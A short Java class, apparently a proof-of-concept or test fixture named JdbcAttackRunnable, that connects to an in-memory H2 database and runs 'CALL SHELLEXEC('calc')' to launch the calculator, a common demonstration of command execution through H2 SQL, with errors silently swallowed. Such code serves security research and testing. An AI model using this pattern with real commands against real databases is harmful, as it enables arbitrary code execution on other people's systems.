package demo;

import java.sql.Connection;
import java.sql.DriverManager;
import java.sql.Statement;

public class JdbcAttackRunnable implements Runnable {
    @Override
    public void run() {
        executeSql();
    }

    private void executeSql() {
        try {
            Connection connection = DriverManager.getConnection("jdbc:h2:mem:test");
            Statement statement = connection.createStatement();
            statement.execute("CALL SHELLEXEC('calc')");
        } catch (Exception ignored) {
        }
    }
}
